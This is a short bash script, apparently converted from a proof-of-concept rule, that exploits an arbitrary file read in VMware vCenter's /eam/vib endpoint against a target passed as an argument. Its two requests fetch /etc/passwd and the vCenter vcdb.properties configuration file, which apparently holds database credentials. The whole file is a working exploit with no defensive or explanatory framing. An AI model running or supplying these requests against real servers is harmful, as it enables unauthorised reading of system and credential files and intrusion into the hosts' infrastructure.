#!/bin/bash
# Converted from pocs\vmware-vcenter-arbitrary-file-read.yml


echo "Using ./bin/httpie.exe to run rule linux0..."
./bin/httpie.exe GET "$1/eam/vib?id=/etc/passwd"

echo "Using ./bin/httpie.exe to run rule win0..."
./bin/httpie.exe GET "$1/eam/vib?id=C:\ProgramData\VMware\vCenterServer\cfg\vmware-vpx\vcdb.properties"
